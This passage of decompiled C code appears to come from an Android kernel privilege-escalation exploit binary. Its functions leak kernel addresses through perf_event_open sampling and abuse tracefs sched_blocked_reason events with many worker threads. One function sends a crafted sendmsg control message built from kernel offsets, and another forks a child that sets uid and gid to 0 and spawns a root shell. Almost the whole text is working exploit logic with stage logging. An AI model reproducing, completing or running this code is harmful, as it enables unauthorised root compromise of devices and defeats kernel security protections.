    pthread_attr_setdetachstate(&local_c0,1);
    iVar1 = pthread_create(&pStack_28,&local_c0,FUN_0010fa04,(void *)0x0);
    if (iVar1 != 0) {
      pcVar8 = strerror(*piVar7);
      FUN_0010d61c("[sh] pthread_create failed: %s\n",pcVar8);
    }
    pthread_attr_destroy(&local_c0);
  }
  _Var5 = getpid();
  _Var3 = getuid();
  FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","after-spawn-root-shell",_Var5,_Var3);
  _Var5 = getpid();
  _Var3 = getuid();
  FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","before-fork-shell",_Var5,_Var3);
  _Var5 = fork();
  if (_Var5 == 0) {
    signal(1,(__sighandler_t)0x0);
    signal(2,(__sighandler_t)0x0);
    signal(0xf,(__sighandler_t)0x0);
    setgid(0);
    setuid(0);
    _Var3 = getuid();
    _Var4 = geteuid();
    pcVar8 = "(interactive)";
    if (DAT_00118b88 != (char *)0x0) {
      pcVar8 = DAT_00118b88;
    }
    FUN_0010d61c("[c] child uid=%d euid=%d cmd=%s\n",_Var3,_Var4,pcVar8);
    if (DAT_00118b88 != (char *)0x0) {
      execl("/system/bin/sh","sh",&DAT_00102d80,DAT_00118b88,0);
      FUN_0010d61c("[c] exec -c FAILED errno=%d\n",*piVar7);
    }
    execl("/system/bin/sh","-sh",0);
    FUN_0010d61c("[c] exec -sh FAILED errno=%d\n",*piVar7);
    execl("/system/bin/toybox","toybox",&DAT_001027a1,0);
    FUN_0010d61c("[c] exec toybox FAILED errno=%d\n",*piVar7);
                    // WARNING: Subroutine does not return
    _exit(3);
  }
  FUN_0010d61c("[d] shell child pid=%d\n",_Var5);
  _Var5 = getpid();
  _Var3 = getuid();
  FUN_0010d61c("\n=== STAGE: %s (pid=%d uid=%d) ===\n","entering-pause-loop",_Var5,_Var3);
  signal(1,(__sighandler_t)0x1);
  signal(2,(__sighandler_t)0x1);
  signal(0xf,(__sighandler_t)0x1);
  lVar6 = 0;
  do {
    _Var5 = getpid();
    _Var3 = getuid();
    FUN_0010d61c("[hb] alive sec=%lu pid=%d uid=%d\n",lVar6 * 0x3c,_Var5,_Var3);
    __seconds = 0x3c;
    do {
      __seconds = sleep(__seconds);
    } while (__seconds != 0);
    lVar6 = lVar6 + 1;
  } while( true );
}



void FUN_0010e530(int param_1)

{
  uint uVar1;
  msghdr local_130;
  iovec local_f0;
  undefined8 local_e0;
  long lStack_d8;
  undefined8 local_d0;
  undefined8 uStack_c8;
  ulong local_c0;
  long lStack_b8;
  long lStack_b0;
  long local_a8;
  long local_a0;
  undefined8 uStack_98;
  undefined8 uStack_90;
  undefined8 uStack_88;
  undefined8 local_80;
  undefined8 uStack_78;
  undefined8 uStack_70;
  long local_68;
  long local_60;
  long lStack_58;
  long lStack_50;
  undefined8 uStack_48;
  undefined8 local_40;
  undefined8 uStack_38;
  undefined8 uStack_30;
  undefined8 uStack_28;
  undefined1 local_4 [4];
  
  uStack_98 = 0;
  uStack_88 = 0;
  uStack_90 = 0;
  uStack_78 = 0;
  local_80 = 0;
  uStack_70 = 0;
  uStack_48 = 0;
  uStack_38 = 0;
  local_40 = 0;
  uStack_28 = 0;
  uStack_30 = 0;
  uStack_c8 = 0;
  local_d0 = 0;
  if (DAT_00118b54 == 0) {
    lStack_d8 = 0;
    uVar1 = 2;
    lStack_b0 = DAT_00118c70;
  }
  else {
    lStack_d8 = DAT_00118b80 + DAT_00118ba0 + -0x148;
    uVar1 = 1;
    lStack_b0 = DAT_00118ba8 + DAT_00118b80;
  }
  local_c0 = (ulong)uVar1;
  local_e0 = 0xc0;
  local_a8 = DAT_00118c70;
  local_a0 = DAT_00118c70;
  lStack_b8 = DAT_00118b98 + DAT_00118b80;
  local_4[0] = 0;
  local_68 = DAT_00118c60 + DAT_00118b80;
  local_60 = DAT_00118c48 + DAT_00118b80;
  local_130.msg_controllen = 0xc0;
  local_130.msg_flags = 0;
  local_130._52_4_ = 0;
  lStack_58 = DAT_00118c50 + DAT_00118b80;
  lStack_50 = DAT_00118c58 + DAT_00118b80;
  local_f0.iov_base = local_4;
  local_f0.iov_len = 1;
  local_130.msg_iov = &local_f0;
  local_130.msg_iovlen = 1;
  local_130.msg_control = &local_e0;
  local_130.msg_namelen = 0;
  local_130._12_4_ = 0;
  local_130.msg_name = (void *)0x0;
  sendmsg(param_1,&local_130,0);
  return;
}



ulong FUN_0010e658(void)

{
  ulong *puVar1;
  ushort uVar2;
  ulong *puVar3;
  ulong *puVar4;
  int __fd;
  int *piVar5;
  long lVar6;
  void *__addr;
  char *pcVar7;
  ulong uVar8;
  ulong uVar9;
  int *piVar10;
  ulong uVar11;
  ulong uVar12;
  ulong *puVar13;
  ulong uVar14;
  int iVar15;
  uint uVar16;
  ulong uVar17;
  ulong uVar18;
  int iVar19;
  long lVar20;
  long lVar21;
  long lVar22;
  long lVar23;
  long lVar24;
  long lVar25;
  long lVar26;
  long lVar27;
  long lVar28;
  long lVar29;
  long lVar30;
  int local_6e0 [130];
  ulong local_4d8 [128];
  undefined8 local_d8;
  undefined8 uStack_d0;
  undefined8 local_c8;
  undefined8 uStack_c0;
  undefined8 local_b8;
  undefined8 uStack_b0;
  undefined8 uStack_a8;
  undefined8 uStack_a0;
  undefined8 local_98;
  undefined8 uStack_90;
  undefined8 uStack_88;
  undefined8 uStack_80;
  undefined8 local_78;
  undefined8 uStack_70;
  undefined8 uStack_68;
  undefined8 uStack_60;
  undefined8 local_58;
  
  local_58 = 0;
  local_d8 = 0x8800000001;
  uStack_d0 = 1;
  local_b8 = 0;
  uStack_a0 = 0;
  uStack_a8 = 0;
  uStack_90 = 0;
  local_98 = 0;
  uStack_80 = 0;
  uStack_88 = 0;
  uStack_70 = 0;
  local_78 = 0;
  uStack_60 = 0;
  uStack_68 = 0;
  uStack_c0 = 0x20;
  local_c8 = 1000000;
  uStack_b0 = 1;
  piVar5 = (int *)__errno();
  *piVar5 = 0;
  lVar6 = syscall(0xf1,&local_d8,0,0xffffffff,0xffffffff,0);
  iVar19 = (int)lVar6;
  if (iVar19 < 0) {
    iVar19 = *piVar5;
    pcVar7 = strerror(iVar19);
    FUN_0010d61c("[-] perf_event_open errno=%d (%s)\n",iVar19,pcVar7);
    return 0;
  }
  __addr = mmap((void *)0x0,0x41000,3,1,iVar19,0);
  if (__addr == (void *)0xffffffffffffffff) {
    FUN_0010d61c("[-] mmap errno=%d\n",*piVar5);
    close(iVar19);
    return 0;
  }
  ioctl(iVar19,0x2403,0);
  ioctl(iVar19,0x2400,0);
  local_4d8[0]._0_1_ = 0;
  __fd = open("/dev/null",1);
  iVar15 = 400000;
  do {
    write(__fd,local_4d8,1);
    iVar15 = iVar15 + -1;
  } while (iVar15 != 0);
  close(__fd);
  ioctl(iVar19,0x2401,0);
  uVar17 = *(ulong *)((long)__addr + 0x400);
  DataMemoryBarrier(2,3);
  memset(local_4d8,0,0x400);
  uVar12 = uVar17;
  if (0x3ffff < uVar17) {
    uVar12 = 0x40000;
  }
  uVar16 = 0;
  local_6e0[2] = 0;
  local_6e0[3] = 0;
  local_6e0[0] = 0;
  local_6e0[1] = 0;
  local_6e0[6] = 0;
  local_6e0[7] = 0;
  local_6e0[4] = 0;
  local_6e0[5] = 0;
  local_6e0[10] = 0;
  local_6e0[0xb] = 0;
  local_6e0[8] = 0;
  local_6e0[9] = 0;
  local_6e0[0xe] = 0;
  local_6e0[0xf] = 0;
  local_6e0[0xc] = 0;
  local_6e0[0xd] = 0;
  local_6e0[0x12] = 0;
  local_6e0[0x13] = 0;
  local_6e0[0x10] = 0;
  local_6e0[0x11] = 0;
  local_6e0[0x16] = 0;
  local_6e0[0x17] = 0;
  local_6e0[0x14] = 0;
  local_6e0[0x15] = 0;
  local_6e0[0x1a] = 0;
  local_6e0[0x1b] = 0;
  local_6e0[0x18] = 0;
  local_6e0[0x19] = 0;
  local_6e0[0x1e] = 0;
  local_6e0[0x1f] = 0;
  local_6e0[0x1c] = 0;
  local_6e0[0x1d] = 0;
  local_6e0[0x22] = 0;
  local_6e0[0x23] = 0;
  local_6e0[0x20] = 0;
  local_6e0[0x21] = 0;
  local_6e0[0x26] = 0;
  local_6e0[0x27] = 0;
  local_6e0[0x24] = 0;
  local_6e0[0x25] = 0;
  local_6e0[0x2a] = 0;
  local_6e0[0x2b] = 0;
  local_6e0[0x28] = 0;
  local_6e0[0x29] = 0;
  local_6e0[0x2e] = 0;
  local_6e0[0x2f] = 0;
  local_6e0[0x2c] = 0;
  local_6e0[0x2d] = 0;
  local_6e0[0x32] = 0;
  local_6e0[0x33] = 0;
  local_6e0[0x30] = 0;
  local_6e0[0x31] = 0;
  local_6e0[0x36] = 0;
  local_6e0[0x37] = 0;
  local_6e0[0x34] = 0;
  local_6e0[0x35] = 0;
  local_6e0[0x3a] = 0;
  local_6e0[0x3b] = 0;
  local_6e0[0x38] = 0;
  local_6e0[0x39] = 0;
  local_6e0[0x3e] = 0;
  local_6e0[0x3f] = 0;
  local_6e0[0x3c] = 0;
  local_6e0[0x3d] = 0;
  local_6e0[0x42] = 0;
  local_6e0[0x43] = 0;
  local_6e0[0x40] = 0;
  local_6e0[0x41] = 0;
  local_6e0[0x46] = 0;
  local_6e0[0x47] = 0;
  local_6e0[0x44] = 0;
  local_6e0[0x45] = 0;
  local_6e0[0x4a] = 0;
  local_6e0[0x4b] = 0;
  local_6e0[0x48] = 0;
  local_6e0[0x49] = 0;
  local_6e0[0x4e] = 0;
  local_6e0[0x4f] = 0;
  local_6e0[0x4c] = 0;
  local_6e0[0x4d] = 0;
  local_6e0[0x52] = 0;
  local_6e0[0x53] = 0;
  local_6e0[0x50] = 0;
  local_6e0[0x51] = 0;
  local_6e0[0x56] = 0;
  local_6e0[0x57] = 0;
  local_6e0[0x54] = 0;
  local_6e0[0x55] = 0;
  local_6e0[0x5a] = 0;
  local_6e0[0x5b] = 0;
  local_6e0[0x58] = 0;
  local_6e0[0x59] = 0;
  local_6e0[0x5e] = 0;
  local_6e0[0x5f] = 0;
  local_6e0[0x5c] = 0;
  local_6e0[0x5d] = 0;
  local_6e0[0x62] = 0;
  local_6e0[99] = 0;
  local_6e0[0x60] = 0;
  local_6e0[0x61] = 0;
  local_6e0[0x66] = 0;
  local_6e0[0x67] = 0;
  local_6e0[100] = 0;
  local_6e0[0x65] = 0;
  local_6e0[0x6a] = 0;
  local_6e0[0x6b] = 0;
  local_6e0[0x68] = 0;
  local_6e0[0x69] = 0;
  local_6e0[0x6e] = 0;
  local_6e0[0x6f] = 0;
  local_6e0[0x6c] = 0;
  local_6e0[0x6d] = 0;
  local_6e0[0x72] = 0;
  local_6e0[0x73] = 0;
  local_6e0[0x70] = 0;
  local_6e0[0x71] = 0;
  local_6e0[0x76] = 0;
  local_6e0[0x77] = 0;
  local_6e0[0x74] = 0;
  local_6e0[0x75] = 0;
  local_6e0[0x7a] = 0;
  local_6e0[0x7b] = 0;
  local_6e0[0x78] = 0;
  local_6e0[0x79] = 0;
  local_6e0[0x7e] = 0;
  local_6e0[0x7f] = 0;
  local_6e0[0x7c] = 0;
  local_6e0[0x7d] = 0;
  uVar18 = 0;
  if (uVar17 != 0) {
    uVar18 = 0;
    uVar17 = 0;
    do {
      piVar5 = (int *)((long)__addr + uVar17 + 0x1000);
      uVar2 = *(ushort *)((long)piVar5 + 6);
      if ((ulong)uVar2 == 0) break;
      if (*piVar5 == 9) {
        uVar8 = *(ulong *)(piVar5 + 2);
        uVar14 = uVar8;
        if (0x1f < uVar8) {
          uVar14 = 0x20;
        }
        if (uVar8 != 0) {
          uVar8 = 0;
          do {
            uVar9 = *(ulong *)(piVar5 + uVar8 * 2 + 4);
            if (0xffffffbfffffffff < uVar9 + 0x4000000000) {
              iVar15 = (int)uVar18;
              if (iVar15 < 20000) {
                (&DAT_00118c80)[iVar15] = uVar9;
                uVar18 = (ulong)(iVar15 + 1);
              }
              if (0 < (int)uVar16) {
                uVar11 = (ulong)uVar16;
                piVar10 = local_6e0;
                puVar13 = local_4d8;
                do {
                  if (*puVar13 == (uVar9 & 0xffffffbfffe00000)) {
                    *piVar10 = *piVar10 + 1;
                    goto LAB_0010e874;
                  }
                  uVar11 = uVar11 - 1;
                  piVar10 = piVar10 + 1;
                  puVar13 = puVar13 + 1;
                } while (uVar11 != 0);
                if (0x7f < (int)uVar16) goto LAB_0010e874;
              }
              local_4d8[(int)uVar16] = uVar9 & 0xffffffbfffe00000;
              local_6e0[(int)uVar16] = 1;
              uVar16 = uVar16 + 1;
            }
LAB_0010e874:
            uVar8 = uVar8 + 1;
          } while (uVar8 != uVar14);
        }
      }
      uVar17 = uVar17 + uVar2;
    } while (uVar17 < uVar12);
  }
  munmap(__addr,0x41000);
  close(iVar19);
  if (uVar16 == 0) {
    return 0;
  }
  if ((int)uVar16 < 1) {
    uVar12 = 0;
  }
  else {
    iVar19 = 0;
    uVar12 = 0;
    uVar17 = (ulong)uVar16;
    puVar13 = local_4d8;
    piVar5 = local_6e0;
    do {
      if (iVar19 < *piVar5) {
        uVar12 = *puVar13;
        iVar19 = *piVar5;
      }
      uVar17 = uVar17 - 1;
      puVar13 = puVar13 + 1;
      piVar5 = piVar5 + 1;
    } while (uVar17 != 0);
  }
  uVar17 = 0;
  if (0xffffff < uVar12) {
    uVar17 = uVar12 - 0x1000000;
  }
  uVar16 = (uint)uVar18;
  if ((int)uVar16 < 1) {
    return 0;
  }
  uVar8 = 0xffffffffffffffff;
  uVar14 = uVar18;
  puVar13 = &DAT_00118c80;
  do {
    uVar11 = *puVar13;
    uVar9 = uVar11;
    if (uVar8 <= uVar11) {
      uVar9 = uVar8;
    }
    if (uVar12 + 0x1000000 <= uVar11 || uVar11 < uVar17) {
      uVar9 = uVar8;
    }
    uVar14 = uVar14 - 1;
    uVar8 = uVar9;
    puVar13 = puVar13 + 1;
  } while (uVar14 != 0);
  if (uVar9 == 0xffffffffffffffff) {
    return 0;
  }
  uVar12 = uVar9 & 0xffffffffffe00000 | 0x80000;
  if ((int)uVar16 < 1) {
    FUN_0010d61c("[*] perf: samples=%d cand=0x%llx hits=%llu\n",uVar18,uVar12,0);
    goto LAB_0010eaec;
  }
  if (uVar16 < 4) {
    uVar14 = 0;
    uVar17 = 0;
LAB_0010ea9c:
    lVar6 = uVar18 - uVar14;
    puVar13 = &DAT_00118c80 + uVar14;
    do {
      if (uVar12 <= *puVar13 && *puVar13 - uVar12 >> 0x18 == 0) {
        uVar17 = uVar17 + 1;
      }
      lVar6 = lVar6 + -1;
      puVar13 = puVar13 + 1;
    } while (lVar6 != 0);
  }
  else {
    lVar6 = 0;
    lVar20 = 0;
    lVar21 = 0;
    lVar22 = 0;
    uVar14 = uVar18 & 0x7ffffffc;
    puVar13 = (ulong *)&DAT_00118c90;
    uVar17 = uVar14;
    do {
      puVar1 = puVar13 + -2;
      puVar3 = puVar13 + -1;
      puVar4 = puVar13 + 1;
      uVar8 = *puVar13;
      uVar17 = uVar17 - 4;
      puVar13 = puVar13 + 4;
      lVar23 = -(ulong)(uVar12 <= *puVar1);
      lVar24 = -(ulong)(uVar12 <= *puVar3);
      lVar25 = -(ulong)(uVar12 <= uVar8);
      lVar26 = -(ulong)(uVar12 <= *puVar4);
      lVar27 = -(ulong)(*puVar1 - uVar12 < 0x1000000);
      lVar28 = -(ulong)(*puVar3 - uVar12 < 0x1000000);
      lVar29 = -(ulong)(uVar8 - uVar12 < 0x1000000);
      lVar30 = -(ulong)(*puVar4 - uVar12 < 0x1000000);
      lVar6 = lVar6 - CONCAT17((byte)((ulong)lVar23 >> 0x38) & (byte)((ulong)lVar27 >> 0x38),
                               CONCAT16((byte)((ulong)lVar23 >> 0x30) &
                                        (byte)((ulong)lVar27 >> 0x30),
                                        CONCAT15((byte)((ulong)lVar23 >> 0x28) &
                                                 (byte)((ulong)lVar27 >> 0x28),
                                                 CONCAT14((byte)((ulong)lVar23 >> 0x20) &
                                                          (byte)((ulong)lVar27 >> 0x20),
                                                          CONCAT13((byte)((ulong)lVar23 >> 0x18) &
                                                                   (byte)((ulong)lVar27 >> 0x18),
                                                                   CONCAT12((byte)((ulong)lVar23 >>
                                                                                  0x10) &
                                                                            (byte)((ulong)lVar27 >>
                                                                                  0x10),
                                                                            CONCAT11((byte)((ulong)
                                                  lVar23 >> 8) & (byte)((ulong)lVar27 >> 8),
                                                  (byte)lVar23 & (byte)lVar27)))))));
      lVar20 = lVar20 - CONCAT17((byte)((ulong)lVar24 >> 0x38) & (byte)((ulong)lVar28 >> 0x38),
                                 CONCAT16((byte)((ulong)lVar24 >> 0x30) &
                                          (byte)((ulong)lVar28 >> 0x30),
                                          CONCAT15((byte)((ulong)lVar24 >> 0x28) &
                                                   (byte)((ulong)lVar28 >> 0x28),
                                                   CONCAT14((byte)((ulong)lVar24 >> 0x20) &
                                                            (byte)((ulong)lVar28 >> 0x20),
                                                            CONCAT13((byte)((ulong)lVar24 >> 0x18) &
                                                                     (byte)((ulong)lVar28 >> 0x18),
                                                                     CONCAT12((byte)((ulong)lVar24
                                                                                    >> 0x10) &
                                                                              (byte)((ulong)lVar28
                                                                                    >> 0x10),
                                                                              CONCAT11((byte)((ulong
                                                  )lVar24 >> 8) & (byte)((ulong)lVar28 >> 8),
                                                  (byte)lVar24 & (byte)lVar28)))))));
      lVar21 = lVar21 - CONCAT17((byte)((ulong)lVar25 >> 0x38) & (byte)((ulong)lVar29 >> 0x38),
                                 CONCAT16((byte)((ulong)lVar25 >> 0x30) &
                                          (byte)((ulong)lVar29 >> 0x30),
                                          CONCAT15((byte)((ulong)lVar25 >> 0x28) &
                                                   (byte)((ulong)lVar29 >> 0x28),
                                                   CONCAT14((byte)((ulong)lVar25 >> 0x20) &
                                                            (byte)((ulong)lVar29 >> 0x20),
                                                            CONCAT13((byte)((ulong)lVar25 >> 0x18) &
                                                                     (byte)((ulong)lVar29 >> 0x18),
                                                                     CONCAT12((byte)((ulong)lVar25
                                                                                    >> 0x10) &
                                                                              (byte)((ulong)lVar29
                                                                                    >> 0x10),
                                                                              CONCAT11((byte)((ulong
                                                  )lVar25 >> 8) & (byte)((ulong)lVar29 >> 8),
                                                  (byte)lVar25 & (byte)lVar29)))))));
      lVar22 = lVar22 - CONCAT17((byte)((ulong)lVar26 >> 0x38) & (byte)((ulong)lVar30 >> 0x38),
                                 CONCAT16((byte)((ulong)lVar26 >> 0x30) &
                                          (byte)((ulong)lVar30 >> 0x30),
                                          CONCAT15((byte)((ulong)lVar26 >> 0x28) &
                                                   (byte)((ulong)lVar30 >> 0x28),
                                                   CONCAT14((byte)((ulong)lVar26 >> 0x20) &
                                                            (byte)((ulong)lVar30 >> 0x20),
                                                            CONCAT13((byte)((ulong)lVar26 >> 0x18) &
                                                                     (byte)((ulong)lVar30 >> 0x18),
                                                                     CONCAT12((byte)((ulong)lVar26
                                                                                    >> 0x10) &
                                                                              (byte)((ulong)lVar30
                                                                                    >> 0x10),
                                                                              CONCAT11((byte)((ulong
                                                  )lVar26 >> 8) & (byte)((ulong)lVar30 >> 8),
                                                  (byte)lVar26 & (byte)lVar30)))))));
    } while (uVar17 != 0);
    uVar17 = lVar21 + lVar6 + lVar22 + lVar20;
    if (uVar14 != uVar18) goto LAB_0010ea9c;
  }
  FUN_0010d61c("[*] perf: samples=%d cand=0x%llx hits=%llu\n",uVar18,uVar12,uVar17);
  if (99 < uVar17 && uVar18 <= uVar17 << 1) {
    return uVar12;
  }
LAB_0010eaec:
  FUN_0010d61c("[!] perf leak weak\n");
  return 0;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

char * FUN_0010eb18(void)

{
  ulong uVar1;
  char *pcVar2;
  ulong uVar3;
  long lVar4;
  int iVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  bool bVar12;
  bool bVar13;
  int iVar14;
  int iVar15;
  int *piVar16;
  char *pcVar17;
  ssize_t sVar18;
  char *pcVar19;
  long lVar20;
  ulong uVar21;
  undefined4 *puVar22;
  ulong uVar23;
  char *pcVar24;
  ulong uVar25;
  long lVar26;
  long lVar27;
  long lVar28;
  long lVar29;
  ulong uVar30;
  char cVar31;
  uint uVar32;
  ulong uVar33;
  long lVar34;
  uint uVar35;
  void *pvVar36;
  ulong uVar37;
  pthread_t *ppVar38;
  uint *puVar39;
  char *pcVar40;
  ulong uVar41;
  void *pvVar42;
  int iVar43;
  long lVar44;
  uint local_28c;
  long local_288;
  pthread_t apStack_268 [32];
  char *local_168 [33];
  
  iVar14 = access("/sys/kernel/tracing/events/sched/sched_blocked_reason/format",4);
  if (iVar14 != 0) {
    piVar16 = (int *)__errno();
    iVar14 = *piVar16;
    pcVar17 = strerror(iVar14);
    FUN_0010d61c("[-] tracefs not accessible errno=%d (%s)\n",iVar14,pcVar17);
    return (char *)0x0;
  }
  iVar14 = open("/sys/kernel/tracing/events/sched/sched_blocked_reason/format",0);
  if (-1 < iVar14) {
    pcVar17 = malloc(0x2000);
    if (pcVar17 == (char *)0x0) {
LAB_0010ed18:
      close(iVar14);
    }
    else {
      uVar41 = 0;
      while (uVar41 < 0x1fff) {
        sVar18 = read(iVar14,pcVar17 + uVar41,uVar41 ^ 0x1fff);
        if (sVar18 < 0) {
          free(pcVar17);
          goto LAB_0010ed18;
        }
        if ((sVar18 == 0) || (uVar41 = sVar18 + uVar41, 0x100000 < uVar41)) break;
      }
      close(iVar14);
      pcVar17[uVar41] = '\0';
      pcVar19 = strstr(pcVar17,"ID:");
      if (pcVar19 != (char *)0x0) {
        DAT_00118b5c = atoi(pcVar19 + 3);
      }
      pcVar19 = strstr(pcVar17,"caller");
      if ((pcVar19 != (char *)0x0) && (pcVar19 = strstr(pcVar19,"offset:"), pcVar19 != (char *)0x0))
      {
        DAT_00118b60 = atoi(pcVar19 + 7);
      }
      pcVar19 = strstr(pcVar17,"pid_t pid");
      if (((pcVar19 != (char *)0x0) || (pcVar19 = strstr(pcVar17," pid;"), pcVar19 != (char *)0x0))
         && (pcVar19 = strstr(pcVar19,"offset:"), pcVar19 != (char *)0x0)) {
        DAT_00118b64 = atoi(pcVar19 + 7);
      }
      pcVar19 = strstr(pcVar17,"io_wait");
      if ((pcVar19 != (char *)0x0) && (pcVar19 = strstr(pcVar19,"offset:"), pcVar19 != (char *)0x0))
      {
        DAT_00118b68 = atoi(pcVar19 + 7);
      }
      free(pcVar17);
      if ((-1 < (int)DAT_00118b5c) && (-1 < DAT_00118b60)) {
        FUN_0010d61c("[*] tracefs id=%d caller_off=%d pid_off=%d io_wait_off=%d\n",DAT_00118b5c,
                     DAT_00118b60,DAT_00118b64,DAT_00118b68);
        pcVar17 = getenv("Q2_TR_PIDFILTER");
        if (pcVar17 == (char *)0x0) {
          uVar35 = 0;
        }
        else {
          iVar14 = strcmp(pcVar17,"1");
          uVar35 = (uint)(iVar14 == 0);
        }
        DAT_0013fd80 = uVar35;
        pcVar17 = getenv("Q2_TR_IOFILTER");
        if (pcVar17 == (char *)0x0) {
          DAT_0013fd84 = 0;
        }
        else {
          iVar14 = strcmp(pcVar17,"1");
          DAT_0013fd84 = (uint)(iVar14 == 0);
        }
        FUN_0010d61c("[*] tracefs filters pid=%d io=%d twc=0x%llx\n",uVar35,DAT_0013fd84,
                     DAT_00118c68);
        DAT_0013fd88 = 0;
        DAT_0013fd98 = (char *)0x0;
        DAT_0013fda0 = 0;
        DAT_0013fda8 = (char *)0x0;
        DAT_0013fdb0 = 0;
        DAT_0013fd90 = 0;
        DAT_0013fdb8 = 0;
        pcVar17 = getenv("Q2_TR_WORKERS");
        if ((pcVar17 == (char *)0x0) || (*pcVar17 == '\0')) {
          uVar35 = 0x20;
        }
        else {
          local_168[0] = (char *)0x0;
          piVar16 = (int *)__errno();
          *piVar16 = 0;
          lVar20 = strtol(pcVar17,local_168,0);
          uVar35 = 0x20;
          if (((*piVar16 == 0) && (local_168[0] != (char *)0x0)) &&
             (uVar35 = 0x20, (lVar20 < 0x100001 && 0 < lVar20) && *local_168[0] == '\0')) {
            uVar35 = (uint)lVar20;
          }
        }
        pcVar17 = getenv("Q2_TR_HOLD_MS");
        if ((pcVar17 == (char *)0x0) || (*pcVar17 == '\0')) {
          iVar14 = 1000;
        }
        else {
          local_168[0] = (char *)0x0;
          piVar16 = (int *)__errno();
          *piVar16 = 0;
          lVar20 = strtol(pcVar17,local_168,0);
          iVar14 = 1000;
          if (((*piVar16 == 0) && (local_168[0] != (char *)0x0)) &&
             (iVar14 = 1000, (lVar20 < 0x100001 && 0 < lVar20) && *local_168[0] == '\0')) {
            iVar14 = (int)lVar20;
          }
        }
        if (uVar35 < 3) {
          uVar35 = 2;
        }
        pvVar42 = (void *)0x0;
        DAT_0013fdc0 = 0;
        DAT_0013fdc4 = 0;
        if (0x1f < uVar35) {
          uVar35 = 0x20;
        }
        pvVar36 = (void *)(ulong)uVar35;
        ppVar38 = apStack_268;
        DAT_0013fdc8 = 0;
        uRam000000000013fed4 = 0;
        _DAT_0013fecc = 0;
        uRam000000000013fee4 = 0;
        _DAT_0013fedc = 0;
        uRam000000000013fef4 = 0;
        _DAT_0013feec = 0;
        uRam000000000013ff04 = 0;
        _DAT_0013fefc = 0;
        uRam000000000013ff14 = 0;
        _DAT_0013ff0c = 0;
        uRam000000000013ff24 = 0;
        _DAT_0013ff1c = 0;
        uRam000000000013ff34 = 0;
        _DAT_0013ff2c = 0;
        uRam000000000013ff44 = 0;
        _DAT_0013ff3c = 0;
        uRam000000000013fdd4 = 0;
        _DAT_0013fdcc = 0;
        uRam000000000013fde4 = 0;
        _DAT_0013fddc = 0;
        uRam000000000013fdf4 = 0;
        _DAT_0013fdec = 0;
        uRam000000000013fe04 = 0;
        _DAT_0013fdfc = 0;
        uRam000000000013fe14 = 0;
        _DAT_0013fe0c = 0;
        uRam000000000013fe24 = 0;
        _DAT_0013fe1c = 0;
        uRam000000000013fe34 = 0;
        _DAT_0013fe2c = 0;
        uRam000000000013fe44 = 0;
        _DAT_0013fe3c = 0;
        uRam000000000013fe54 = 0;
        _DAT_0013fe4c = 0;
        uRam000000000013fe64 = 0;
        _DAT_0013fe5c = 0;
        uRam000000000013fe74 = 0;
        _DAT_0013fe6c = 0;
        uRam000000000013fe84 = 0;
        _DAT_0013fe7c = 0;
        uRam000000000013fe94 = 0;
        _DAT_0013fe8c = 0;
        uRam000000000013fea4 = 0;
        _DAT_0013fe9c = 0;
        uRam000000000013feb4 = 0;
        _DAT_0013feac = 0;
        uRam000000000013fec4 = 0;
        _DAT_0013febc = 0;
        DAT_0013ff4c = 0;
        do {
          pthread_create(ppVar38,(pthread_attr_t *)0x0,FUN_0010f91c,pvVar42);
          pvVar42 = (void *)((long)pvVar42 + 1);
          ppVar38 = ppVar38 + 1;
        } while (pvVar36 != pvVar42);
        while (DAT_0013fdc0 < (int)uVar35) {
          usleep(100);
        }
        pvVar42 = (void *)0x0;
        uVar35 = 0;
        DAT_0013ff4c = 0;
        do {
          if (0 < (int)(&DAT_0013fdcc)[(long)pvVar42]) {
            (&DAT_001bff90)[(int)uVar35] = (&DAT_0013fdcc)[(long)pvVar42];
            uVar35 = uVar35 + 1;
            DAT_0013ff4c = uVar35;
          }
          pvVar42 = (void *)((long)pvVar42 + 1);
        } while ((pvVar42 < pvVar36) && ((int)uVar35 < 0x40));
        if ((int)uVar35 < 0x40) {
          lVar20 = syscall(0xb2);
          uVar41 = (ulong)DAT_0013ff4c;
          if (0 < (int)DAT_0013ff4c) {
            piVar16 = &DAT_001bff90;
            uVar21 = uVar41;
            do {
              if (*piVar16 == (int)lVar20) goto LAB_0010f02c;
              uVar21 = uVar21 - 1;
              piVar16 = piVar16 + 1;
            } while (uVar21 != 0);
          }
          uVar41 = (ulong)(DAT_0013ff4c + 1);
          (&DAT_001bff90)[(int)DAT_0013ff4c] = (int)lVar20;
          DAT_0013ff4c = DAT_0013ff4c + 1;
        }
        else {
          uVar41 = 0x40;
        }
LAB_0010f02c:
        FUN_0010d61c("[*] tracefs filtering to %d TIDs (workers=%d hold_ms=%d)\n",uVar41,pvVar36,
                     iVar14);
        iVar15 = open("/sys/kernel/tracing/tracing_on",1);
        if (-1 < iVar15) {
          write(iVar15,&DAT_00102ad1,1);
          close(iVar15);
        }
        iVar15 = open("/sys/kernel/tracing/trace",1);
        if (-1 < iVar15) {
          write(iVar15,&DAT_00102ad1,1);
          close(iVar15);
        }
        iVar15 = open("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable",1);
        if (-1 < iVar15) {
          write(iVar15,&DAT_00102ad1,1);
          close(iVar15);
        }
        iVar15 = open("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable",1);
        if (-1 < iVar15) {
          sVar18 = write(iVar15,&DAT_001025d4,1);
          iVar15 = close(iVar15);
          if (sVar18 == 1) {
            iVar15 = open("/sys/kernel/tracing/tracing_on",1);
            if (-1 < iVar15) {
              sVar18 = write(iVar15,&DAT_001025d4,1);
              iVar15 = close(iVar15);
              if (sVar18 == 1) {
                DAT_0013fdc4 = 1;
                usleep(iVar14 * 1000);
                iVar14 = open("/sys/kernel/tracing/tracing_on",1);
                if (-1 < iVar14) {
                  write(iVar14,&DAT_00102ad1,1);
                  close(iVar14);
                }
                DAT_0013fdc8 = 1;
                ppVar38 = apStack_268;
                do {
                  pthread_join(*ppVar38,(void **)0x0);
                  pvVar36 = (void *)((long)pvVar36 - 1);
                  ppVar38 = ppVar38 + 1;
                } while (pvVar36 != (void *)0x0);
                iVar14 = open("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable",1);
                if (-1 < iVar14) {
                  write(iVar14,&DAT_00102ad1,1);
                  close(iVar14);
                }
                uVar41 = sysconf(0x61);
                uVar35 = 0;
